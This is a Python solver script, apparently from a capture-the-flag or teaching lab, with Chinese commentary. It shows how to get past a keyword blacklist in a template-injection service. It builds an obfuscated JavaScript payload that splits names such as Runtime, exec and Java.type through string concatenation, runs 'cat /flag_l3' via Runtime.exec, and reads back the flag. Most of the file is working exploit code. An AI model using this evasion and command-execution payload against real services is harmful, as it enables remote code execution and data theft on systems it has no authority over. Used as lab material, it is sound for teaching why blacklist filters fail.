"""L3 · 绕过天真的关键字黑名单

filtered 服务在把参数拼进模板之前，会删掉这些连续字样：
    Runtime / getRuntime / ProcessBuilder / Java.type / exec / Scanner / java.lang

这是企业里最常见的"修复"方式 —— 加个 WAF 黑名单。它的问题在于：
JavaScript 是真正的编程语言，字符串可以拼接、属性可以用下标访问。
于是我们让 payload 里永远不出现完整的敏感词：

    Java.type      -> Java["type"]
    java.lang      -> "java.la" + "ng"
    Runtime        -> "R" + "untime"
    getRuntime     -> ["get" + "Run" + "time"]()
    exec           -> ["ex" + "ec"](...)
    Scanner        -> "java.util.Sc" + "anner"

过滤发生在字符串层面，拼接发生在引擎求值层面 —— 两者不在同一个抽象层，
所以黑名单永远追不上语言的表达能力。

跑法：python3 04_bypass.py
"""

import sys

from _util import FILTERED, cell, find_flag, report

PAYLOAD = (
    'new (Java["type"]("java.util.Sc"+"anner"))('
    'Java["type"]("java.la"+"ng.R"+"untime")["get"+"Run"+"time"]()'
    '["ex"+"ec"]("cat /flag_l3").getInputStream()'
    ').next()'
)


def main():
    print("L3 · 黑名单绕过\n")
    print("  原始 payload（含敏感词）:")
    print('    Java.type("java.lang.Runtime").getRuntime().exec("cat /flag_l3")')
    print("\n  拆分后的 payload（不含任何完整敏感词）:")
    print("    %s\n" % PAYLOAD)

    d = report(FILTERED, PAYLOAD)
    value = cell(d.get("rendered", ""))
    print("  服务端收到的 param: %s" % d.get("param", "")[:120])
    print("  注入单元格的计算结果: %s\n" % value)

    flag = find_flag(value)
    if not flag:
        print("[-] 没拿到 flag。检查 param 字段里敏感词是不是被删掉了一部分。",
              file=sys.stderr)
        return 1

    print("[+] L3 flag: %s" % flag)
    print("\n要点：黑名单删的是字符，JS 拼接用的是语义。二者不同层，绕过是必然的。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
